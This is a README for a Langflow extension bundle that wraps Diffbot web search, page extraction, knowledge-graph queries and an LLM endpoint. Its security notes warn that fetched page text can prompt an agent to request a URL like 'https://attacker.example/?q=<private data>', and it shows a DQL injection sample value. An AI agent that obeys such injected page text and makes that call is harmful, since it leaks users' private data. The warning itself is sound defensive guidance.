# lfx-diffbot

Diffbot components for [Langflow](https://langflow.org), packaged as a Langflow Extension Bundle (bundle name `diffbot`).
Saved flows reference components as `ext:diffbot:<Class>@official`.

| Component | Class | What it does |
| --- | --- | --- |
| Diffbot Web Search | `DiffbotWebSearch` | Ranked live-web results with snippets |
| Diffbot Extract | `DiffbotExtract` | A page as clean Markdown, or structured article/product/… fields |
| Diffbot Organization Search | `DiffbotOrganizationSearch` | Companies in the Knowledge Graph |
| Diffbot Person Search | `DiffbotPersonSearch` | People in the Knowledge Graph |
| Diffbot News Search | `DiffbotNewsSearch` | News articles in the Knowledge Graph |
| Diffbot KG Query (DQL) | `DiffbotDqlQuery` | Raw DQL against the Knowledge Graph |
| Diffbot LLM Ask | `DiffbotLlmAsk` | Cited answers from Diffbot's LLM, optionally as JSON |

All components are read-only and work on the canvas and in Agent Tool Mode.

> **Pre-release.** Until the package is on PyPI, install from git:
> `uv pip install "lfx-diffbot @ git+https://github.com/diffbot/lfx-diffbot"`.

## Requirements

Langflow 1.13.x–1.14.x and later 1.x releases (`lfx>=1.13,<2`; tested on 1.13.5 and 1.14.1) and Python 3.10–3.13.

## Install

Install into the same environment as Langflow, then restart Langflow:

```bash
uv pip install lfx-diffbot     # or: pip install lfx-diffbot
lfx extension list             # should show lfx-diffbot, bundle diffbot, slot @official
```

**Docker:** build a derived image:

```dockerfile
FROM langflowai/langflow:1.14.1
RUN uv pip install lfx-diffbot
```

**Development:** `uv pip install -e .` (or `lfx extension dev`). The components import shared helpers from the
`lfx_diffbot` package, so copying the component files into `LANGFLOW_COMPONENTS_PATH` without installing the
package is not supported.

## Configure your Diffbot token

Every component has a required **Diffbot API Token** field.

1. In Langflow, open **Settings → Global Variables** and create a variable named `DIFFBOT_API_TOKEN` with type **Credential**.
2. Use *Apply To Fields* to bind it to **Diffbot API Token**, or select it from the field's dropdown.

For servers and Docker, set `DIFFBOT_API_TOKEN=<token>` in the environment together with
`LANGFLOW_VARIABLES_TO_GET_FROM_ENVIRONMENT=DIFFBOT_API_TOKEN`. Langflow imports it per user as a Credential.

Security notes:

- The token is never a tool argument and is never visible to the model.
- The components do not read server environment variables or `~/.diffbot` themselves, so one operator's token is never shared with other users by accident.
- Set `LANGFLOW_REMOVE_API_KEYS=True` on shared instances, and leave keys out when exporting flows.
- Treat fetched page and search text as untrusted input to the agent. Text on a page could prompt an agent to extract a
  URL such as `https://attacker.example/?q=<private data>`, which carries that data out. Do not combine Diffbot Extract
  with tools that read private data unless Langflow's tool approval is on.

## Components

Inputs marked ✱ are exposed to agents in Tool Mode. Numeric options are advanced and not agent-visible.

### Diffbot Web Search
Inputs: ✱ Query; Max Results (1–50), Snippet Length, Max Tokens. Outputs: Results (`Data` list), Table (`DataFrame`).

### Diffbot Extract
Inputs: ✱ URL, ✱ Page Type (`analyze` returns Markdown; others return the structured fields as JSON, then the body);
Fetch Timeout (1,000–120,000 ms), Max Characters (default 20,000; `0` means no cap). Outputs: Markdown (`Message`), Data.
The cap does not apply to the `objects` field of Data. A URL without a scheme gets `https://`; URLs with credentials,
`localhost`, or non-public IP addresses are rejected.

### Diffbot Organization Search
Builds a DQL `type:Organization` query from ✱ Organization Name (`name`), ✱ Homepage (`homepageUri`),
✱ Industry (`categories.name`), ✱ City / Country (`location.city.name`, `location.country.name`), ✱ Ownership
(`isPublic`), and advanced employee and revenue ranges (`nbEmployees`, `revenue.value`).
At least one filter is required. Outputs: Results, Table. *Full Records* returns complete entities.

### Diffbot Person Search
✱ Person Name (`name`), ✱ Employer and ✱ Job Title (`employments`; matched on the same role when both are set),
✱ City / Country. At least one filter is required.

### Diffbot News Search
✱ Mentions (comma-separated, up to 5; `tags.label`), ✱ Article Text (`text`), ✱ Article Title (`title`),
✱ Publisher (`siteName`), ✱ Language, ✱ Since / Until (`YYYY-MM-DD`; `date`). Needs a narrowing filter
(language alone is not enough); results are newest first.
By default the Knowledge Graph searches only about the last 6 months. When Since or Until is more than 150 days old,
the component asks for the full archive (`searchArchive=1`). There is no Offset.

Search values are always escaped into quoted DQL string literals, so a value such as `foo" OR type:Person` cannot add clauses.

### Diffbot KG Query (DQL)
✱ DQL Query (raw), Max Results (1–1000), Offset (not supported for `type:Article`). For experts.

Raw DQL and *Full Records* output is limited: strings are cut at 4,000 characters, and whole rows stop being added after
100,000 characters (at least one row is returned). The component status shows "showing N of M" when rows were dropped.

### Diffbot LLM Ask
✱ Prompt; System Prompt, JSON Schema (advanced). Outputs: Answer (`Message`), Structured (`Data`).
The response stream is collected into one message.

Connecting both outputs of a component sends one request per run. The exception is LLM Ask without a JSON Schema,
where Answer and Structured are different requests.

## Using with Agents (Tool Mode)

1. Open a Diffbot component's header menu and enable **Tool Mode**.
2. Connect its **Toolset** output to the Agent's **Tools** port.
3. Edit each action's Description and Slug, or toggle Enabled, in the Agent's tool settings.

Each component exposes a single action. Models write poor DQL, so leave **Diffbot KG Query (DQL)** out of agent toolsets and prefer the Organization / Person / News search tools.

## Example flow

A starter flow JSON is not shipped yet. To build one: add **Chat Input**, an **Agent**, and **Chat Output**; add
**Diffbot Web Search**, **Diffbot Extract**, and **Diffbot Organization Search**, enable Tool Mode on each and
connect their Toolset outputs to the Agent's Tools port; bind the `DIFFBOT_API_TOKEN` global variable to each
token field and set the Agent's model key; connect Chat Input → Agent → Chat Output.

## Troubleshooting

- **Components missing:** confirm the package is installed in the same environment as Langflow, restart Langflow, and run `lfx extension list`.
- **`bundle-shadowed`:** two copies of the `diffbot` bundle are installed; uninstall one.
- **HTTP 401 errors:** check the `DIFFBOT_API_TOKEN` global variable is a valid token and applied to the field.
- **Rate limits (HTTP 429):** retry after the delay in the error message.

## Development

```bash
uv sync
uv run pytest                       # offline unit tests
uv run ruff check . && uv run ruff format --check . && uv run pyright
uv run lfx extension validate src/lfx_diffbot
DIFFBOT_API_TOKEN=... uv run pytest -m live   # 7 real API calls (costs credits)
```

Releases are tag-driven (`release.yml`, PyPI trusted publishing). Nothing publishes until a maintainer pushes a `v*` tag.
The version in `pyproject.toml` and `src/lfx_diffbot/extension.json` must match the tag.
Live and integration workflows run on pushes to `main`, manual dispatch, and on the 1st and 15th of each month.
Live tests never run on pull requests. Without the `DIFFBOT_API_TOKEN` repository secret, push and scheduled runs
skip them with a warning, and a manual run fails.

## License

MIT
